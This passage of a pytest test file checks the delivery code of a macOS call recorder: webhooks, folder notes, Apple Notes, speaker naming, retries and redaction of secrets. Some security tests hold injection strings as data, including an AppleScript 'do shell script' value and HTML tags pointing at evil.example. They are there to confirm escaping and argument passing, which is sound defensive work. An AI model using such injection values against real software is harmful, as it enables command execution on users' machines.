    # A guest called David with an address of his own stays a guest.
    assert "owner" not in deliver.participants([{"name": "David", "email": "david@acme.example"}], "David Levi")[0]


@pytest.mark.parametrize("url,ok", [
    ("https://hooks.example/abc", True), (" https://hooks.example/abc ", True), ("http://127.0.0.1:8080/x", True),
    ("https://hooks.example/a b", False), ("https://hooks.example/a\tb", False), ("https://hooks.example/a\nb", False),
    ("https://hooks.example/a\x00b", False), ("https://hooks.example/a\x7fb", False), ("https://hooks .example/x", False),
    ("https://hooks.example:port/x", False), ("http://hooks.example/x", False), (5, False), (None, False),
])
def test_webhook_address(url, ok):
    import deliver
    assert bool(deliver.webhook_url(url)) == ok


def test_unexpected_webhook_error_never_logs_the_address(tmp_path, call, write_config, monkeypatch, capsys):
    import http.client

    import deliver
    monkeypatch.setattr(deliver, "keychain_secret", lambda name: "")
    secret = "https://hooks.example/s3cret-token-path?key=abc123"

    class Opener:
        def open(self, *a, **k):
            raise http.client.InvalidURL(f"URL can't contain control characters. {secret!r}")
    monkeypatch.setattr(deliver.urllib.request, "build_opener", lambda *a: Opener())
    c = write_config(conf(tmp_path, destinations={"crm": {"type": "webhook", "url": secret}}, sharing={"internal": "crm"}))
    assert not deliver.deliver(c, call)
    st = open(os.path.join(call, ".delivered.json")).read()
    out = capsys.readouterr()
    assert "InvalidURL" in st and "s3cret" not in st and "abc123" not in st
    assert "s3cret" not in out.err + out.out and "abc123" not in out.err + out.out
    # A network error that quotes the address is cut down to its kind as well.
    import urllib.error

    class Opener2:
        def open(self, *a, **k):
            raise urllib.error.URLError(f"cannot connect to {secret}")
    monkeypatch.setattr(deliver.urllib.request, "build_opener", lambda *a: Opener2())
    assert not deliver.deliver(c, call)
    assert "s3cret" not in open(os.path.join(call, ".delivered.json")).read() + capsys.readouterr().err


# ---------------------------------------------------------------- refused for good; written twice

@pytest.mark.parametrize("status", [400, 401, 404, 410, 422])
def test_webhook_4xx_is_final_not_retried(tmp_path, call, write_config, hook, monkeypatch, capsys, status):
    import deliver
    monkeypatch.setattr(deliver, "keychain_secret", lambda name: "")
    Hook.status = status
    c = write_config(conf(tmp_path, destinations={"crm": {"type": "webhook", "url": hook}}, sharing={"internal": "crm"}))
    assert deliver.deliver(c, call)                                   # nothing left to try: the app stops
    assert not os.path.exists(os.path.join(call, ".deliver-pending"))
    st = json.load(open(os.path.join(call, ".delivered.json")))["crm"]
    assert st["ok"] is False and st["final"] is True and st["error"] == f"HTTP {status}"   # still shown as failed
    assert f"HTTP {status}" in capsys.readouterr().err and len(Hook.got) == 1
    Hook.status = 200
    assert deliver.deliver(c, call) and len(Hook.got) == 1            # not sent again by itself
    # Sent again once its settings change, or when asked to.
    c2 = write_config(conf(tmp_path, destinations={"crm": {"type": "webhook", "url": hook + "2"}}, sharing={"internal": "crm"}))
    assert deliver.deliver(c2, call) and len(Hook.got) == 2
    assert json.load(open(os.path.join(call, ".delivered.json")))["crm"]["ok"] is True


@pytest.mark.parametrize("status", [401, 403])
def test_refused_webhook_is_sent_again_once_its_secret_changes(tmp_path, call, write_config, hook, monkeypatch, status):
    import deliver
    secret = {"crm": "old-token"}
    monkeypatch.setattr(deliver, "keychain_secret", lambda name: secret.get(name, ""))
    Hook.status = status
    c = write_config(conf(tmp_path, destinations={"crm": {"type": "webhook", "url": hook, "auth": "bearer"}},
                          sharing={"internal": "crm"}))
    assert deliver.deliver(c, call) and deliver.deliver(c, call) and len(Hook.got) == 1   # refused for good
    assert "old-token" not in open(os.path.join(call, ".delivered.json")).read()
    Hook.status = 200
    secret["crm"] = "new-token"                                       # the owner fixed it in the Keychain
    assert deliver.deliver(c, call) and len(Hook.got) == 2
    assert Hook.got[1][0]["authorization"] == "Bearer new-token"


def test_webhook_on_this_mac_skips_the_proxy(tmp_path, call, write_config, hook, monkeypatch):
    import deliver
    monkeypatch.setattr(deliver, "keychain_secret", lambda name: "")
    for k in ("http_proxy", "HTTP_PROXY", "https_proxy", "HTTPS_PROXY", "no_proxy", "NO_PROXY", "all_proxy", "ALL_PROXY"):
        monkeypatch.delenv(k, raising=False)
    monkeypatch.setenv("http_proxy", "http://127.0.0.1:9")            # nothing listens there
    c = write_config(conf(tmp_path, destinations={"crm": {"type": "webhook", "url": hook}}, sharing={"internal": "crm"}))
    assert deliver.deliver(c, call) and len(Hook.got) == 1


def test_final_failure_is_tried_again_when_asked(tmp_path, call, write_config, hook, monkeypatch):
    import deliver
    monkeypatch.setattr(deliver, "keychain_secret", lambda name: "")
    Hook.status = 403
    c = write_config(conf(tmp_path, destinations={"crm": {"type": "webhook", "url": hook}}, sharing={"internal": "crm"}))
    assert deliver.deliver(c, call)
    Hook.status = 200
    assert deliver.deliver(c, call, again=True) and len(Hook.got) == 2
    assert json.load(open(os.path.join(call, ".delivered.json")))["crm"]["ok"] is True


@pytest.mark.parametrize("status", [408, 429, 500, 503])
def test_webhook_later_statuses_are_retried(tmp_path, call, write_config, hook, monkeypatch, status):
    import deliver
    monkeypatch.setattr(deliver, "keychain_secret", lambda name: "")
    Hook.status = status
    c = write_config(conf(tmp_path, destinations={"crm": {"type": "webhook", "url": hook}}, sharing={"internal": "crm"}))
    assert not deliver.deliver(c, call) and os.path.exists(os.path.join(call, ".deliver-pending"))
    assert "final" not in json.load(open(os.path.join(call, ".delivered.json")))["crm"]


def test_a_final_failure_does_not_hide_one_still_owed(tmp_path, call, write_config, hook, monkeypatch):
    import deliver
    monkeypatch.setattr(deliver, "keychain_secret", lambda name: "")
    Hook.status = 404
    c = write_config(conf(tmp_path, destinations={"crm": {"type": "webhook", "url": hook},
                                                  "vault": {"type": "folder", "path": str(tmp_path / "gone" / "x")}},
                          sharing={"internal": ["crm", "vault"]}))
    assert not deliver.deliver(c, call) and os.path.exists(os.path.join(call, ".deliver-pending"))
    assert not deliver.deliver(c, call) and len(Hook.got) == 1   # the folder is tried again, the webhook isn't


def test_rerun_after_a_crash_rewrites_the_same_note(tmp_path, call, write_config):
    """Stopped after writing the note, before .delivered.json was saved: no "… (2).md"."""
    import deliver
    c = write_config(conf(tmp_path))
    assert deliver.deliver(c, call)
    folder = tmp_path / "Vault" / "Calls"
    first = os.listdir(folder)
    os.remove(os.path.join(call, ".delivered.json"))
    assert deliver.deliver(c, call) and os.listdir(folder) == first
    # A note of the owner's own with that name is never overwritten: the call's note goes beside it.
    os.remove(os.path.join(call, ".delivered.json"))
    path = folder / first[0]
    path.write_text("my own note\n")
    assert deliver.deliver(c, call)
    assert path.read_text() == "my own note\n" and sorted(os.listdir(folder)) == sorted([first[0], first[0][:-3] + " (2).md"])
    # And again without the state: the (2) note is this call's, so it is the one rewritten.
    os.remove(os.path.join(call, ".delivered.json"))
    assert deliver.deliver(c, call) and len(os.listdir(folder)) == 2
    # Another call with the same title and minute gets its own note.
    other = call + "-b"
    import shutil
    shutil.copytree(call, other, ignore=shutil.ignore_patterns(".delivered.json"))
    assert deliver.deliver(c, other) and len(os.listdir(folder)) == 3


def test_owed_cli(tmp_path, write_config):
    from conftest import run_py
    write_config(conf(tmp_path))
    assert run_py("deliver.py", "owed")[0] == 0
    write_config({"ownerName": "Alex"})
    assert run_py("deliver.py", "owed")[0] == 1


# ---------------------------------------------------------------- names in the note (seen on a live run)

def test_transcript_in_the_note_uses_the_worked_out_names(tmp_path, call, write_config):
    """review.html showed "Dana Cohen" where the folder note still said "Other side"."""
    import deliver
    c = write_config(conf(tmp_path, destinations={"vault": {"type": "folder", "path": str(tmp_path / "Vault" / "Calls"),
                                                            "include": ["summary", "transcript"]}}))
    with open(os.path.join(call, "transcript.md"), "w") as f:
        f.write("# Transcript: Meet\n\nSpeakers: Alex, Other side. Names are matched by voice print; \"Other side\" is everyone.\n\n"
                "[00:01] **Alex:** hello, Other side: can you hear me?\n\n[00:02] **Other side:** yes\n\n"
                "[01:02:03] **Speaker 2:** me too\n")
    with open(os.path.join(call, "speakers.json"), "w") as f:
        json.dump({"Other side": "Dana Cohen", "Speaker 2": "**Bo**\n[[x]] <b>", "Alex": "Alex", "Nobody": 7}, f)
    p = deliver.payload(c, call, ["summary", "transcript"])
    tr = p["transcript_md"]
    assert "[00:02] **Dana Cohen:** yes" in tr and "[01:02:03] **Bo x b:** me too" in tr
    assert "[00:01] **Alex:** hello, Other side: can you hear me?" in tr      # only the label, never the words
    assert tr.splitlines()[2].startswith("Speakers: Alex, Dana Cohen. Names are matched")
    assert deliver.deliver(c, call) is True
    note = open(os.path.join(tmp_path, "Vault", "Calls", os.listdir(tmp_path / "Vault" / "Calls")[0])).read()
    assert "**Dana Cohen:** yes" in note and "**Other side:**" not in note


def test_transcript_without_names_is_as_written(tmp_path, call, write_config):
    import deliver
    assert deliver.named_transcript("[00:01] **Other side:** hi\n", {}) == "[00:01] **Other side:** hi\n"
    assert deliver.speaker_names(call) == {}


def test_names_go_into_transcript_md_itself(tmp_path, call, write_config):
    """A call kept on this Mac has no page: its transcript.md said "Other side" all through, though
    speakers.json had the guest's name. process.sh now writes the names into the file once filed."""
    from conftest import run_py
    import deliver
    write_config(conf(tmp_path))
    tm = os.path.join(call, "transcript.md")
    raw = ("# Transcript: Meet\n\nSpeakers: Alex, Other side. Names are matched by voice print.\n\n"
           "[00:01] **Alex:** hello Other side, shalom \u05e9\u05dc\u05d5\u05dd\n\n[00:02] **Other side:** yes\n")
    with open(tm, "w", encoding="utf-8") as f:
        f.write(raw)
    assert deliver.name_transcript(call) is False            # no speakers.json: untouched
    with open(os.path.join(call, "speakers.json"), "w") as f:
        json.dump({"Other side": "Dana Cohen"}, f)
    assert run_py("deliver.py", "name-transcript", call)[0] == 0
    out = open(tm, encoding="utf-8").read()
    assert out == raw.replace("Alex, Other side.", "Alex, Dana Cohen.").replace("**Other side:**", "**Dana Cohen:**")
    assert oct(os.stat(tm).st_mode & 0o777) == "0o600"
    assert deliver.name_transcript(call) is False            # again: nothing left to change
    assert open(os.path.join(call, ".transcript-labels.md"), encoding="utf-8").read() == raw   # the labels kept
    # A new map (filed again) is applied to the labelled file, not on top of the old names.
    with open(os.path.join(call, "speakers.json"), "w") as f:
        json.dump({"Other side": "Dana Levi"}, f)
    assert deliver.name_transcript(call) and "**Dana Levi:** yes" in open(tm, encoding="utf-8").read()
    # Only the labels of voices it couldn't name, never the owner's name for one of them.
    with open(os.path.join(call, "speakers.json"), "w") as f:
        json.dump({"Other side": "alex", "Alex": "Mallory"}, f)
    assert deliver.name_transcript(call) and open(tm, encoding="utf-8").read() == raw   # back to the labels
    import util
    util.restore_labels(call)
    assert open(tm, encoding="utf-8").read() == raw and not os.path.exists(os.path.join(call, ".transcript-labels.md"))
    # A file that isn't UTF-8 is never rewritten (it would come back mended), nor a link.
    with open(tm, "wb") as f:
        f.write(b"[00:02] **Other side:** \xff\n")
    assert deliver.name_transcript(call) is False and open(tm, "rb").read() == b"[00:02] **Other side:** \xff\n"
    os.remove(tm)
    os.symlink(os.path.join(call, "speakers.json"), tm)
    assert deliver.name_transcript(call) is False


def test_owner_fixes_go_over_the_sessions_names(tmp_path, call, write_config):
    """Fix speaker names (Recent calls): the owner's own names win over speakers.json in the
    transcript, the notes and the review page, and a filing again (a new speakers.json) keeps them."""
    import deliver
    import util
    write_config(conf(tmp_path))
    tm = os.path.join(call, "transcript.md")
    raw = ("# Transcript: Meet\n\nSpeakers: Alex, Other side, Speaker 2. Names are matched by voice print.\n\n"
           "[00:01] **Alex:** hello\n\n[00:02] **Other side:** yes\n\n[00:03] **Speaker 2:** hi\n")
    with open(tm, "w", encoding="utf-8") as f:
        f.write(raw)
    with open(os.path.join(call, "speakers.json"), "w") as f:
        json.dump({"Other side": "Dana Cohen", "Speaker 2": "Bo Lee"}, f)
    fixes = os.path.join(call, util.SPEAKER_FIXES)
    # The session's wrong name put right, a label the session left kept as is, and the owner's own
    # name for a voice (which a session's map may never give).
    with open(fixes, "w") as f:
        json.dump({"Other side": "Michael\nItzhaki", "Speaker 2": "Speaker 2", "Alex": "Alex Smith", "x": 3}, f)
    assert deliver.speaker_names(call) == {"Other side": "Michael Itzhaki", "Alex": "Alex Smith"}
    assert deliver.name_transcript(call)
    out = open(tm, encoding="utf-8").read()
    assert "**Michael Itzhaki:** yes" in out and "**Speaker 2:** hi" in out and "**Alex Smith:** hello" in out
    assert "Speakers: Alex Smith, Michael Itzhaki, Speaker 2." in out
    # Filed again: a new speakers.json, the fixes still stand.
    with open(os.path.join(call, "speakers.json"), "w") as f:
        json.dump({"Other side": "Someone Else"}, f)
    assert deliver.name_transcript(call) is False and open(tm, encoding="utf-8").read() == out
    # Fixes taken away: the sessions' names again, from the labelled file.
    os.remove(fixes)
    assert deliver.name_transcript(call) and "**Someone Else:** yes" in open(tm, encoding="utf-8").read()
    # A link in place of the file is never read.
    os.symlink(os.path.join(call, "speakers.json"), fixes)
    assert util.speaker_fixes(call) == {}


def test_owner_is_never_not_known(tmp_path, call, write_config):
    import deliver
    c = write_config(conf(tmp_path))
    with open(os.path.join(call, "notes.json"), "w") as f:
        json.dump({"participants": [{"name": "Dana Cohen (not known)", "role": "not known", "email": "Not known.", "phone": "n/a",
                                     "notes": "met at a conference"},
                                    {"name": "alex", "role": "Product lead", "email": "unknown"}]}, f)
    with open(os.path.join(call, "summary.md"), "w") as f:
        f.write("# Dana (Acme)\n\n## Participants\nParticipants: Dana Cohen (not known), Alex (not known)\n"
                "- Dana Cohen: budget not known (said at 03:10)\n")
    p = deliver.payload(c, call, ["summary"])
    dana, alex = p["participants"]
    assert dana == {"name": "Dana Cohen", "role": "", "email": "", "phone": "", "notes": "met at a conference"}
    assert alex == {"name": "Alex", "role": "Product lead", "email": "", "owner": True}
    assert "Participants: Dana Cohen, Alex\n" in p["summary_md"]
    assert "budget not known (said at 03:10)" in p["summary_md"]             # a fact about a guest may be unknown
    assert "(not known)" not in deliver.note(p).split("## Participants")[1].splitlines()[1]


@pytest.mark.parametrize("raw,told", [
    ("Dana Levi.", "Dana Levi"), ("\U0001f642 Dana Levi", "Dana Levi"), ("(Dana)", "Dana"), ("Dana  Levi", "Dana Levi"),
    ("Dana Levi (sales)", "Dana Levi"), (unicodedata.normalize("NFD", "Jos\u00e9 Garc\u00eda"), "Jos\u00e9 Garc\u00eda"),
])
def test_the_owner_is_found_by_the_name_the_sessions_were_told(tmp_path, call, write_config, raw, told):
    """The sessions get owner_name(ownerName): their notes name the owner that way."""
    import deliver
    with open(os.path.join(call, "meta.json")) as f:
        meta = json.load(f)
    meta["ownerName"] = raw
    with open(os.path.join(call, "meta.json"), "w") as f:
        json.dump(meta, f)
    with open(os.path.join(call, "notes.json"), "w") as f:
        json.dump({"participants": [{"name": "Sam Roe"}, {"name": told, "role": "not known"}]}, f)
    p = deliver.payload(write_config(conf(tmp_path)), call, [])
    assert p["owner"] == told
    assert p["participants"] == [{"name": "Sam Roe"}, {"name": told, "role": "", "owner": True}]


def test_prompt_never_lets_the_owner_be_unknown(call, write_config):
    import build_prompt
    write_config({"ownerName": "Alex", "notionCallsURL": TEAM})
    out = build_prompt.build(open(os.path.join(os.path.dirname(build_prompt.__file__), "prompt.md")).read(), call)
    assert "Alex is the owner of this recorder and is always known" in out
    assert "Give Alex no guessed role, title or company" in out and 'never "(not known)"' in out


def test_type_letter_case_goes_where_the_type_goes():
    import deliver
    assert deliver._by_type({"sales": ["notes"]}, " Sales ") == ["notes"]
    assert deliver._by_type({"sales": ["notes"]}, "investor") is None
    assert deliver._by_type({"Sales": ["hook"], "sales": []}, "sales") == []   # the exact name first


# ---------------------------------------------------------------- Apple Notes

class FakeNotes:
    """Stands in for /usr/bin/osascript: records each run, keeps notes by id, answers like Notes."""

    def __init__(self):
        self.runs, self.notes, self.fail = [], {}, None
        self.shortcuts, self.installed, self.blind = [], 1, 0   # blind: looks before a new note is found

    def __call__(self, argv, **kw):
        import subprocess
        if argv[0] == "/usr/bin/shortcuts":
            return subprocess.CompletedProcess(argv, 0, self.shortcut(argv), "")
        assert argv[0] == "/usr/bin/osascript" and argv[1] == "-e"
        script, args = argv[2], argv[3:]
        self.runs.append(args)
        if self.fail:
            return subprocess.CompletedProcess(argv, 1, "", self.fail)
        if "delete n" in script:
            if self.notes.get(args[0], {}).get("folder") == args[2:]:
                del self.notes[args[0]]
            return subprocess.CompletedProcess(argv, 0, "", "")
        import re
        if "callrec-unroll" in script:
            return subprocess.CompletedProcess(argv, 0, self.unroll(args), "")
        if "callrec-roll" in script:
            return subprocess.CompletedProcess(argv, 0, "\n".join(self.roll(args)) + "\n", "")
        body = open(args[0], encoding="utf-8").read()
        folder = args[5:]

        def last_line(n):   # the note's plaintext, its last line (AppleScript's comparisons ignore case)
            return re.sub(r"<[^>]*>", "", n["body"]).rstrip("\n").rsplit("\n", 1)[-1].casefold()
        nid = args[2] if self.notes.get(args[2], {}).get("folder") == folder else next(
            (k for m in (args[3], args[4]) for k, n in self.notes.items()
             if n["folder"] == folder and last_line(n).endswith(m.casefold())),
            f"x-coredata://ABC-123/ICNote/p{len(self.notes) + 100}")
        self.notes[nid] = {"body": body, "account": args[1], "folder": folder}
        return subprocess.CompletedProcess(argv, 0, nid + "\n", "")

    @staticmethod
    def lines(n):   # the note's plaintext lines (AppleScript's comparisons ignore case)
        import re
        return [x.casefold() for x in re.sub(r"<[^>]*>", "", n["body"]).split("\n")]

    def shortcut(self, argv):
        """The checklists' shortcut: adds to the one note with that title and marker, else refuses."""
        import notes_shortcut
        if argv[1] == "list":
            return "Another\n" + (notes_shortcut.NAME + "\n") * self.installed
        assert argv[1:3] == ["run", notes_shortcut.NAME]
        q = json.load(open(argv[argv.index("-i") + 1]))
        self.shortcuts.append(q)
        got = [n for n in self.notes.values() if self.lines(n)[0] == q["title"].casefold() and q["marker"] in n["body"]]
        ok = len(got) == 1 and len(self.shortcuts) > self.blind
        if ok:
            got[0]["body"] += "".join(f"<div>{x}</div>\n" for x in re.sub(r"\\([!-/:-@\[-`{-~])", r"\1", q["text"]).split("\n"))
        with open(argv[argv.index("-o") + 1], "w") as f:
            f.write(notes_shortcut.ADDED if ok else notes_shortcut.REFUSED)
        return ""

    def roll(self, args):
        import re
        """The rolling notes' script: account, folder count, folder, then (marker, create, new body
        file, entry file, entry marker) per note. A note is the one with the marker as a whole line."""
        account, nf = args[0], int(args[1])
        folder, rest = args[2:2 + nf], args[2 + nf:]
        out = []
        for i in range(0, len(rest), 5):
            mark, create, new, entry, emark = rest[i:i + 5]
            nid = next((k for k, n in self.notes.items() if n["folder"] == folder and mark.casefold() in self.lines(n)), None)
            if nid is None and create == "1":
                nid = f"x-coredata://ABC-123/ICNote/p{len(self.notes) + 100}"
                self.notes[nid] = {"body": open(new, encoding="utf-8").read(), "account": account, "folder": folder}
            if nid is None:
                out.append("none")
            elif emark.casefold() in self.notes[nid]["body"].casefold():
                out.append("had")
            elif not entry:
                out.append("ready " + re.sub(r"<[^>]*>", "", self.notes[nid]["body"]).split("\n")[0])
            else:
                self.notes[nid]["body"] += open(entry, encoding="utf-8").read()
                out.append("added")
        return out

    def unroll(self, args):
        """The script that takes a call's blocks out: find (account, entry marker, folder), get, set."""
        if args[0] == "find":
            folder = args[3:]
            return "\n".join(k for k, n in self.notes.items() if n["folder"] == folder and args[2].casefold() in self.lines(n))
        if args[0] == "get":
            return self.notes[args[1]]["body"]
        self.notes[args[1]]["body"] = open(args[2], encoding="utf-8").read()
        return ""


@pytest.fixture
def notes(monkeypatch):
    import deliver
    fake = FakeNotes()
    monkeypatch.setattr(deliver.subprocess, "run", fake)
    return fake


def test_apple_notes_settings_check(tmp_path):
    import cfg
    ok = {"type": "apple-notes"}
    assert cfg.check(conf(tmp_path, destinations={"n": ok}, sharing={"internal": "n"})) == []
    assert cfg.check(conf(tmp_path, destinations={"n": {**ok, "folder": "Work/Calls", "account": "iCloud"}},
                          sharing={"internal": "n"})) == []
    for bad in ({"folder": ""}, {"folder": "a//b"}, {"folder": "x\ny"}, {"folder": 3}, {"account": ""}, {"account": "a\x00"}):
        assert cfg.check(conf(tmp_path, destinations={"n": {**ok, **bad}}, sharing={"internal": "n"})), bad


def test_apple_notes_note(tmp_path, call, write_config, notes):
    import deliver
    c = write_config(conf(tmp_path, notionCallsURL=TEAM, sharing={"internal": ["shared", "vault", "notes"]},
                          destinations={"vault": {"type": "folder", "path": str(tmp_path / "Vault" / "Calls")},
                                        "notes": {"type": "apple-notes", "folder": "Work/Calls", "account": "iCloud"}}))
    assert deliver.deliver(c, call)
    (nid, n), = notes.notes.items()
    assert n["account"] == "iCloud" and n["folder"] == ["Work", "Calls"]
    body = n["body"]
    assert body.startswith("<div><h1>Dana Cohen (Acme) — rollout plan</h1></div>")
    assert "<li>☐ Send the plan (Alex)</li>" in body and "<h2>Call feedback</h2>" in body
    # Nothing the model wrote becomes a tag that loads or links: the image is text, the tag escaped.
    assert "<img" not in body and "&lt;img src=https://evil.example/y&gt;" in body and "<a " not in body
    assert "src=" not in body.replace("&lt;img src=", "")
    st = json.load(open(os.path.join(call, ".delivered.json")))
    assert st["notes"]["ok"] and st["notes"]["id"] == nid and st["notes"]["where"] == "Notes › iCloud › Work › Calls"
    assert st["vault"]["ok"]   # the folder went too: both places at once
    # A re-run rewrites the same note.
    st["notes"]["ok"] = False
    json.dump(st, open(os.path.join(call, ".delivered.json"), "w"))
    assert deliver.deliver(c, call)
    assert len(notes.notes) == 1 and notes.runs[-1][2] == nid
    # A run that lost the id (Notes timed out after making the note) finds it by its marker.
    st["notes"] = {"ok": False, "type": "apple-notes"}
    json.dump(st, open(os.path.join(call, ".delivered.json"), "w"))
    assert deliver.deliver(c, call)
    assert list(notes.notes) == [nid] and "Call Recorder: [2026-01-02_1030-meet]" in notes.notes[nid]["body"]
    # A note the owner moved away (or deleted) is left alone: a new one is made.
    notes.notes[nid]["folder"] = ["Recently Deleted"]
    st = json.load(open(os.path.join(call, ".delivered.json")))
    st["notes"]["ok"] = False
    json.dump(st, open(os.path.join(call, ".delivered.json"), "w"))
    assert deliver.deliver(c, call)
    assert len(notes.notes) == 2 and notes.notes[nid]["folder"] == ["Recently Deleted"]


def test_apple_notes_marker_of_one_call_is_not_part_of_anothers():
    import deliver
    a, b = deliver.notes_marker("/x/2026-12-13_1340_Zoom"), deliver.notes_marker("/x/2026-12-13_1340_Zoom-2")
    assert a not in b and b not in a
    assert deliver.notes_marker("/x/2026-12-13_1340_Zoom", old=True) == "Call Recorder: 2026-12-13_1340_Zoom"


def test_apple_notes_note_from_an_older_version_is_rewritten(tmp_path, call, write_config, notes):
    """A note made before the marker had brackets, its id lost: found by the old marker as a whole
    line (so not another call's note whose name starts the same), rewritten, not made twice."""
    import deliver
    c = write_config(conf(tmp_path, sharing={"internal": "notes"}, destinations={"notes": {"type": "apple-notes"}}))
    name = os.path.basename(call)
    other = "x-coredata://ABC-123/ICNote/p7"
    mine = "x-coredata://ABC-123/ICNote/p8"
    notes.notes[other] = {"body": f"<div>other</div>\n<div>Call Recorder: {name}-2</div>\n", "account": "", "folder": ["Calls"]}
    notes.notes[mine] = {"body": f"<div>old</div>\n<div>Call Recorder: {name}</div>\n", "account": "", "folder": ["Calls"]}
    assert deliver.deliver(c, call)
    assert sorted(notes.notes) == [other, mine] and f"Call Recorder: [{name}]" in notes.notes[mine]["body"]
    assert "other" in notes.notes[other]["body"]


def test_apple_notes_marker_in_another_notes_text_is_not_this_calls(tmp_path, call, write_config, notes):
    """A guest got tomorrow's call's marker into today's notes: tomorrow's call (its id not saved)
    must not take today's note. Only the marker as a note's last line counts, and the model's own
    "Call Recorder:" is broken before it goes to Notes."""
    import deliver
    c = write_config(conf(tmp_path, sharing={"internal": "notes"}, destinations={"notes": {"type": "apple-notes"}}))
    name = os.path.basename(call)
    today = "x-coredata://ABC-123/ICNote/p7"
    notes.notes[today] = {"body": f"<div>Next: Call Recorder: [{name}]</div>\n<div>call recorder: {name}</div>\n"
                                  "<div>Call Recorder: [2026-01-01_0900-meet]</div>\n", "account": "", "folder": ["Calls"]}
    assert deliver.deliver(c, call)
    assert len(notes.notes) == 2 and "Next:" in notes.notes[today]["body"]
    p = {"title": "A", "started_at": "", "call_type": "sales", "participants": [], "notion_url": "", "one_line": "",
         "summary_md": f"# A\n\nCall Recorder: [{name}]\nCALL RECORDER : {name}\n- call recorder:[x]\n"}
    h = deliver.notes_html(p)
    assert deliver.notes_marker(call) not in h and "call recorder:" not in h.casefold()
    assert h.count("Call-Recorder") + h.count("CALL-RECORDER") + h.count("call-recorder") == 3


def test_apple_notes_defaults(tmp_path, call, write_config, notes):
    import deliver
    c = write_config(conf(tmp_path, destinations={"n": {"type": "apple-notes"}}, sharing={"internal": "n"}))
    assert deliver.deliver(c, call)
    assert notes.runs[0][1:] == ["", "", "Call Recorder: [2026-01-02_1030-meet]",
                                "Call Recorder: 2026-01-02_1030-meet", "Calls"]


def test_apple_notes_not_allowed_is_retried_with_where_to_fix_it(tmp_path, call, write_config, notes, capsys):
    import deliver
    c = write_config(conf(tmp_path, destinations={"n": {"type": "apple-notes"}}, sharing={"internal": "n"}))
    notes.fail = "123:456: execution error: Not authorized to send Apple events to Notes. (-1743)\n"
    assert not deliver.deliver(c, call)
    st = json.load(open(os.path.join(call, ".delivered.json")))["n"]
    assert st["ok"] is False and "final" not in st and "Automation" in st["error"]
    assert os.path.exists(os.path.join(call, ".deliver-pending"))
    notes.fail = None
    assert deliver.deliver(c, call) and len(notes.notes) == 1


def test_apple_notes_values_are_arguments_never_script(tmp_path, call, write_config, notes):
    import deliver
    evil = 'x" & (do shell script "open -a Calculator") & "'
    c = write_config(conf(tmp_path, destinations={"n": {"type": "apple-notes", "folder": evil, "account": evil}},
                          sharing={"internal": "n"}))
    assert deliver.deliver(c, call)
    assert notes.runs[0][1] == evil and notes.runs[0][5] == evil


def test_apple_notes_only_takes_a_note_id_back(tmp_path, call, write_config, notes, monkeypatch):
    import subprocess
    import deliver
    c = write_config(conf(tmp_path, destinations={"n": {"type": "apple-notes"}}, sharing={"internal": "n"}))
    monkeypatch.setattr(deliver.subprocess, "run", lambda a, **k: subprocess.CompletedProcess(a, 0, "hello\n", ""))
    assert not deliver.deliver(c, call)


def test_apple_notes_old_id_from_state_must_be_a_note_id(tmp_path, call, write_config, notes):
    import deliver
    c = write_config(conf(tmp_path, destinations={"n": {"type": "apple-notes"}}, sharing={"internal": "n"}))
    json.dump({"n": {"ok": False, "type": "apple-notes", "id": "-e do shell script"}}, open(os.path.join(call, ".delivered.json"), "w"))
    assert deliver.deliver(c, call)
    assert notes.runs[0][2] == ""


def test_notes_html_escapes_and_formats():
    import deliver
    p = {"title": "T", "participants": [{"name": "Dana"}], "started_at": "2026-01-02T10:30:00+02:00", "call_type": "other_business",
         "notion_url": "", "one_line": "x", "actions": [], "followups": [],
         "summary_md": "# A <b>title</b> **x**\n\n## Notes\n- **Bold** [site](https://e.example/a) and <script>x</script>\n"
                       "1. first\n- [x] done\n\n```\n<i>code</i>\n```\n> quoted <style>\n"}
    h = deliver.notes_html(p)
    assert h.startswith("<div><h1>A &lt;b&gt;title&lt;/b&gt; <b>x</b></h1></div>\n<div><i>2026-01-02 10:30 · other business · Dana</i></div>")
    assert "<li><b>Bold</b> site (https://e.example/a) and &lt;script&gt;x&lt;/script&gt;</li>" in h
    assert "<li>1. first</li>" in h and "<li>☑ done</li>" in h
    assert "<div>&lt;i&gt;code&lt;/i&gt;</div>" in h and "<div>quoted &lt;style&gt;</div>" in h
    assert not [t for t in __import__("re").findall(r"<(/?\w+)", h) if t.strip("/") not in ("div", "h1", "h2", "h3", "i", "b", "ul", "li", "br")]


def test_apple_notes_in_connections_and_doctor_words(tmp_path):
    import calltypes
    import integrations
    item = next(x for x in integrations.ITEMS if x["id"] == "apple-notes")
    assert item["status"]({"destinations": {"n": {"type": "apple-notes"}}}, {})[0] == "on"
    assert item["status"]({}, {})[0] == "off"
    assert calltypes._dest_words("n", {"n": {"type": "apple-notes"}}) == "your Apple Notes folder 'n'"


def test_apple_notes_missing_account_is_final(tmp_path, call, write_config, notes):
    import deliver
    c = write_config(conf(tmp_path, destinations={"n": {"type": "apple-notes", "account": "iClould"}}, sharing={"internal": "n"}))
    notes.fail = "1:2: execution error: no account named iClould in Notes (1001)\n"
    assert deliver.deliver(c, call)   # nothing left to try until the settings change
    st = json.load(open(os.path.join(call, ".delivered.json")))["n"]
    assert st["final"] is True and "account" in st["error"]


def test_retype_away_from_apple_notes_removes_the_note(tmp_path, call, write_config, notes):
    import deliver
    import refile
    c = write_config(conf(tmp_path, destinations={"n": {"type": "apple-notes", "folder": "Calls"}}, sharing={"internal": "n"}))
    assert deliver.deliver(c, call) and len(notes.notes) == 1
    st = json.load(open(os.path.join(call, ".delivered.json")))
    st["n"]["ok"] = False   # its last rewrite failed: the note is still removed
    json.dump(st, open(os.path.join(call, ".delivered.json"), "w"))
    refile.tidy_destinations(c, call, [])
    assert notes.notes == {} and json.load(open(os.path.join(call, ".delivered.json"))) == {}


def test_delivery_names_from_the_labelled_transcript(tmp_path, call, write_config):
    """After name-transcript, a session's map that renames a voice-print name and reuses that name
    for another voice must not merge the two voices in the delivered note."""
    import deliver
    c = write_config(conf(tmp_path))
    with open(os.path.join(call, "transcript.md"), "w") as f:
        f.write("# Transcript: Meet\n\nSpeakers: Dana Cohen, Speaker 2. x\n\n[00:01] **Dana Cohen:** one\n\n[00:02] **Speaker 2:** two\n")
    with open(os.path.join(call, "speakers.json"), "w") as f:
        json.dump({"Dana Cohen": "Michael Levi", "Speaker 2": "Dana Cohen"}, f)
    assert deliver.name_transcript(call)
    tr = deliver.payload(c, call, ["transcript"])["transcript_md"]
    assert "**Michael Levi:** one" in tr and "**Dana Cohen:** two" in tr


# ---------------------------------------------------------------- Apple Notes: action items and people

def rn(**kw):
